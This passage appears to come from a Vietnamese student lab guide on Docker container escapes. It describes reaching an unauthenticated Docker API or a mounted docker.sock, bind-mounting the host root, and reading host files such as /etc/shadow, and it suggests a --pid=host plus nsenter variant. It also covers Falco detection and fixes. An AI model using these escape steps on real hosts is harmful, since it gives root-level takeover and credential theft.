- **Chuỗi tấn công chính (Primary Chain) — SUCCESS.** Chuỗi bắt đầu từ lỗ hổng RCE trên web. Container ứng dụng kết nối tới `api-exposed:2375` qua mạng nội bộ. Đoạn payload Python (được mã hóa base64 rồi truyền qua lỗ hổng injection để tránh lỗi cú pháp shell) đã gọi Docker API khởi tạo một container `ubuntu` với cấu hình `Binds:["/:/host:ro"]`, thực thi lệnh `cat /host/root/HOST_PROOF.txt` và trả về nguyên văn chuỗi bằng chứng trên máy chủ để hiển thị trong kết quả. Như vậy, kẻ tấn công có thể chiếm quyền kiểm soát máy chủ chỉ từ **một lỗi duy nhất trong mã nguồn ứng dụng**, không hề cần người quản trị phải cấu hình sai cờ bảo mật trên chính container web ở bước leo thang. *(Ghi chú kỹ thuật lúc hoàn thiện PoC: ở bản đầu, bước xóa container ngay sau khi đọc log thỉnh thoảng gặp lỗi HTTP **409 Conflict** do tiến trình container chưa kịp dừng hẳn. Nhóm đã xử lý bằng cách thêm tham số `?force=1&v=1` và đặt thao tác này trong khối `try/except` để kết quả hiển thị rõ ràng và container tạm được dọn dẹp sau khi chạy.)*
- **Escape qua `docker.sock` — SUCCESS.** Từ bên trong `dsl-socket`, nhóm đã dùng chính socket được mount vào để yêu cầu daemon khởi động một container mới có bind-mount thư mục gốc của host và đọc được tệp đánh dấu trên host. Cờ `:ro` không ngăn được thao tác này vì mọi chức năng của API vẫn có thể được gọi như bình thường.
- **Cổng TCP 2375 mở — SUCCESS, không hề có xác thực.** Cũng là API đó, nhưng lần này người dùng có thể truy cập trực tiếp qua TCP mà không cần cung cấp thông tin xác thực. Bất cứ ai có đường mạng tới cổng này đều có thể điều khiển daemon.
- **Liên hệ với phần Phát hiện (nối tiếp mục 6C ở Workstream 4):** Từ góc nhìn phòng thủ, cả ba kịch bản qua API này đều **để lại khá nhiều dấu hiệu**. Cảm biến của Falco theo dõi hoạt động lúc chạy và phát cảnh báo khi phát hiện hành vi truy cập `docker.sock`, khởi chạy một container có bind-mount thư mục host, hay đọc các đường dẫn nhạy cảm kiểu `cat /host/...`. Bạn sẽ thấy những con số cảnh báo cụ thể này ngay ở Workstream 4.

> **Lưu ý về tính trung thực học thuật:** Hãy luôn nhớ rằng 3 con đường trên đại diện cho *3 điều kiện tiên quyết tách biệt nhau*. Khi báo cáo, hãy đặt con đường Web RCE → API làm **chuỗi minh họa chính** (vì tính thực tế cao, không đòi hỏi admin cấu hình sai trên container bị RCE). Còn 2 kịch bản mount `docker.sock` và chạy `--privileged` được trình bày như những **kịch bản độc lập** có nêu rõ điều kiện giả định ban đầu. Đừng gộp cả ba thành một cách khai thác chung cho mọi tình huống.

---

## E. Nâng cao (tùy chọn nếu bạn còn dư thời gian)

- **Đo thời gian thực hiện chuỗi tấn công để minh họa trên slide:** Bạn hãy thử bấm giờ và đếm số dòng code xem: kể từ khoảnh khắc "có được RCE trong container web" cho tới lúc "đọc được `/etc/shadow` của máy chủ thật", tổng cộng tốn bao nhiêu dòng script và mất đúng bao nhiêu giây thực thi? Đưa số liệu bạn tự đo được lên slide mở đầu sẽ giúp người nghe hình dung cụ thể tốc độ và quy mô của chuỗi tấn công.
- **Biểu diễn trực tiếp biến thể `--pid=host` + `nsenter`** (chính là kết quả từ Thử thách 2 của bạn) và đặt nó cạnh kỹ thuật bind-mount để hội đồng thấy nhóm hiểu cơ chế của hệ điều hành và có thể giải thích sự khác biệt giữa hai cách làm, thay vì chỉ nhớ một mẫu payload.

---

## F. Bàn giao cho bạn phụ trách tổng hợp báo cáo và slide (workstream 5)

Khi hoàn tất phần việc của mình, bạn hãy tập hợp các nội dung và bằng chứng dưới đây rồi gửi cho bạn phụ trách tổng hợp báo cáo và slide ở Workstream 5 nhé:

- **2–3 câu trả lời ngắn gọn, rõ ý** cho câu hỏi thuyết trình ở đầu bài (giải thích ngay vì sao truy cập được `docker.sock` hay TCP `2375` có thể dẫn đến quyền tương đương `root` trên host).
- **Sơ đồ luồng của chuỗi chính** (từ lỗi Web RCE → truy cập Docker API qua mạng nội bộ → yêu cầu tạo container mới có bind-mount ổ đĩa host → đọc dữ liệu máy thật), trong đó nhớ tô đậm trường cấu hình nguy hiểm nhất là `HostConfig.Binds`.
- **Ảnh chụp màn hình bằng chứng sắc nét:** một tấm chụp kết quả chèn lệnh `id` qua URL, và một tấm chụp dòng chữ `HOST PROOF … RESULT: SUCCESS` khi chạy chuỗi end-to-end.
- **Một câu kết luận về cách khắc phục:** chỉ rõ vì sao gắn cờ `:ro` ("socket read-only") **không phải** là biện pháp khắc phục hiệu quả và giải thích nên xử lý thế nào (tốt nhất là không mount socket, nếu bắt buộc phải dùng thì đặt proxy lọc lệnh phía trước và kết hợp với cô lập mạng) — kèm theo kết quả chứng minh quyền ghi từ Thử thách 1 nếu bạn đã hoàn thành thử thách này nhé!
